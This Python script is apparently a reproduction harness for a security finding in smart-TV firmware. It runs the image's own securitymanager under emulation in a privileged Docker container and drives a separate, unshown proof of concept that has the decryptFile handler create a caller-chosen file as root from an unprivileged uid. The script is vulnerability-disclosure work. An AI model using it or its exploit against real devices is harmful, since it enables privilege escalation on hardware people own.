#!/usr/bin/env python3
"""Run a firmware image's own securitymanager under qemu-user and drive decryptFile as uid 505.

Run this on a Linux or macOS computer, not on the television. For each root
filesystem given, inside a privileged linux/arm/v7 container (Docker with
binfmt qemu-arm), it:

  1. mounts an overlay over a read-only bind of the root filesystem, and
     binds the image's bsppart (bsp/usr/lib holds the vendor HAL libraries
     securitymanager links against);
  2. starts the image's ls-hubd with its security checks disabled (under
     qemu-user /proc/<pid>/exe is the emulator, so the hub cannot resolve
     roles; the access-control half of the finding is therefore NOT shown
     here, and arm C cannot be refused);
  3. starts the image's /usr/sbin/securitymanager as root;
  4. runs decryptfile_root_write.py with the image's own Python interpreter
     in a process that has dropped to uid/gid 505, and reads its summary.

Per image it reports the decryptFile reply and the owner, mode and content
check of arm B's output file. "root write: yes" means the shipped handler
created the caller-chosen path as uid 0 with the caller's plaintext.

Requirements: Python 3.8+, standard library only; Docker able to run
linux/arm/v7 containers with --privileged. The root filesystem and bsppart
trees are only read.

Example:
  python3 run_emulated.py \\
      --image <ROOTFS_DIR>:<BSPPART_DIR>/bsp

Run only against firmware you are entitled to analyze.
"""

import argparse
import json
import os
import shutil
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
POC = "decryptfile_root_write.py"

INNER_SH = r"""
# /var/run is a symlink into /tmp on these images
mkdir -p /tmp/lsconf /tmp/var/run/luna-service2 /tmp/var/run/ls2
mkdir -p /var/run/luna-service2 /var/run/ls2 2>/dev/null
sed -e 's/^Enabled=true/Enabled=false/' -e 's/^FailureMode=.*/FailureMode=noop/' \
    -e 's#^ExecPrefix=.*#ExecPrefix=#' /etc/luna-service2/ls-hubd.conf > /tmp/lsconf/ls-hubd.conf
/usr/sbin/ls-hubd --conf /tmp/lsconf/ls-hubd.conf > /tmp/hub.out 2>&1 &
# the hub is slow to come up under qemu: wait for its socket, then settle
i=0
while [ ! -S /var/run/luna-service2/com.palm.hub ] && [ $i -lt 120 ]; do sleep 1; i=$((i+1)); done
echo "HUB SOCKET after ${i}s"
sleep 8
LD_LIBRARY_PATH=/bsp/usr/lib /usr/sbin/securitymanager > /tmp/sm.out 2>&1 &
sleep 40
PY=""
for p in /usr/bin/python3.12 /usr/bin/python3.10 /usr/bin/python3.8 /usr/bin/python2.7; do
  [ -x "$p" ] && { PY="$p"; break; }
done
echo "INTERPRETER $PY"
cp /b/poc.py /tmp/poc.py
"$PY" -c 'import os,sys; os.setgroups([]); os.setgid(505); os.setuid(505); os.chdir("/tmp"); os.execv(sys.argv[1], [sys.argv[1], "/tmp/poc.py", "--keep"])' "$PY"
echo "POC_EXIT $?"
ls -ln /tmp/poc0062-*/
echo "--- securitymanager log (tail)"
tail -5 /tmp/sm.out
"""

OUTER_SH = r"""
set -e
mkdir -p /w /r
mount -t tmpfs t /w
mkdir -p /w/u /w/k
mount -t overlay o -o lowerdir=/lower,upperdir=/w/u,workdir=/w/k /r
mount -t proc proc /r/proc
mount -t tmpfs tmpfs /r/tmp
mount --bind /dev /r/dev
mkdir -p /r/b /r/bsp
mount --bind /b /r/b
mount --bind /bspl /r/bsp
# some extracted trees lost their execute bits; restore them in the overlay only
find /r/bin /r/sbin /r/usr/bin /r/usr/sbin -type f ! -perm -100 -exec chmod 755 {} + 2>/dev/null
set +e
chroot /r /bin/sh /b/inner.sh
"""


def run_image(rootfs, bsp, docker):
    # /tmp, not $TMPDIR: Docker Desktop shares /tmp with the VM but not /var/folders
    work = tempfile.mkdtemp(prefix="dfw-", dir="/tmp")
    try:
        shutil.copy(os.path.join(HERE, POC), os.path.join(work, "poc.py"))
        with open(os.path.join(work, "inner.sh"), "w") as f:
            f.write(INNER_SH)
        with open(os.path.join(work, "outer.sh"), "w") as f:
            f.write(OUTER_SH)
        bspdir = bsp or os.path.join(work, "nobsp")
        os.makedirs(bspdir, exist_ok=True)
        cmd = [docker, "run", "--rm", "--platform", "linux/arm/v7", "--privileged",
               "-v", "%s:/lower:ro" % rootfs, "-v", "%s:/bspl:ro" % bspdir,
               "-v", "%s:/b" % work, "busybox", "sh", "/b/outer.sh"]
        r = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=600)
        return r.stdout
    finally:
        shutil.rmtree(work, ignore_errors=True)


def summarize(text):
    summary = {}
    for line in text.splitlines():
        if line.startswith("SUMMARY "):
            summary = json.loads(line[8:])
    b = summary.get("attack", {})
    o = b.get("output", {})
    return {
        "caller_uid": summary.get("uid"),
        "reply": b.get("reply"),
        "output": o,
        "root_write": bool(o.get("present") and o.get("uid") == 0 and o.get("is_plaintext")),
    }


def release(rootfs):
    try:
        with open(os.path.join(rootfs, "etc", "starfish-release")) as f:
            return f.read().strip()
    except OSError:
        return "?"


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--image", action="append", required=True, metavar="ROOTFS[:BSP]",
                    help="extracted rootfs.pak tree, optionally ':' and the bsppart bsp tree")
    ap.add_argument("--docker", default="docker")
    ap.add_argument("--log", action="store_true", help="print each container's full output")
    args = ap.parse_args()

    rows = []
    for spec in args.image:
        rootfs, _, bsp = spec.partition(":")
        rootfs = os.path.expanduser(rootfs)
        bsp = os.path.expanduser(bsp) if bsp else None
        text = run_image(rootfs, bsp, args.docker)
        if args.log:
            print(text)
        s = summarize(text)
        rows.append((rootfs, s))
        print("== %s" % rootfs)
        print("   %s" % release(rootfs))
        print("   caller uid=%s  reply=%s" % (s["caller_uid"], "".join((s["reply"] or "").split())))
        print("   arm B output=%s" % json.dumps(s["output"], sort_keys=True))
        print("   root write: %s" % ("yes" if s["root_write"] else "no"))
    return 0 if all(s["root_write"] for _, s in rows) else 1


if __name__ == "__main__":
    sys.exit(main())
